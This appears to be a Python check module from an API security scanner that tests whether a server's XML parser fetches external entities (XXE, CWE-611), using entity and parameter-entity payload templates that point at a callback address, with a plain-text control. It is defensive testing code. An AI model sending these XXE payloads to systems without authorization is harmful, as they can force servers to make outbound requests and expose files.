"""XML external entities: the parser fetches an address named in the document's own header.

Tried only where a plain XML document is accepted first. The control sends the
address as ordinary text inside the document: a fetch then is not the parser's
doing. The entity names an address made for this request and nothing else: no
file is read.
"""

from __future__ import annotations

from engines.api_testing.checks.injection_blind import Env, callback_proof
from engines.api_testing.injection_common import Candidate, allow, fill
from engines.api_testing.proof import ProofTest, is_real_success

CLS = "xxe"
CWE = "CWE-611"
XML = "application/xml"
PLAIN, AS_TEXT = allow(CLS, '<?xml version="1.0"?><fkx>1</fkx>', '<?xml version="1.0"?><fkx>{url}</fkx>')
ENTITY, PARAMETER = allow(
    CLS,
    '<?xml version="1.0"?><!DOCTYPE fkx [<!ENTITY x SYSTEM "{url}">]><fkx>&x;</fkx>',
    '<?xml version="1.0"?><!DOCTYPE fkx [<!ENTITY % x SYSTEM "{url}"> %x;]><fkx>1</fkx>',
)


def applies(cand: Candidate) -> bool:
    return cand.location == "body"


def build(cand: Candidate, env: Env) -> list[ProofTest]:
    def document(template: str):
        return lambda address: cand.raw(fill(CLS, template, url=address.url).encode(), XML)

    return [callback_proof(
        cand, env, [document(ENTITY), document(PARAMETER)], control=document(AS_TEXT),
        starting=cand.raw(fill(CLS, PLAIN).encode(), XML), accepts=is_real_success,
        test_id="FK-INJ030", title="The XML parser fetches external entities", cwe=CWE, severity="high",
        description=("An XML document sent to this route named an external entity, and the server fetched the "
                     "entity's address. The same address sent as ordinary text in the document was not fetched. "
                     "The same mechanism can read files on the server; that was not tried."),
    )]  # fmt: skip
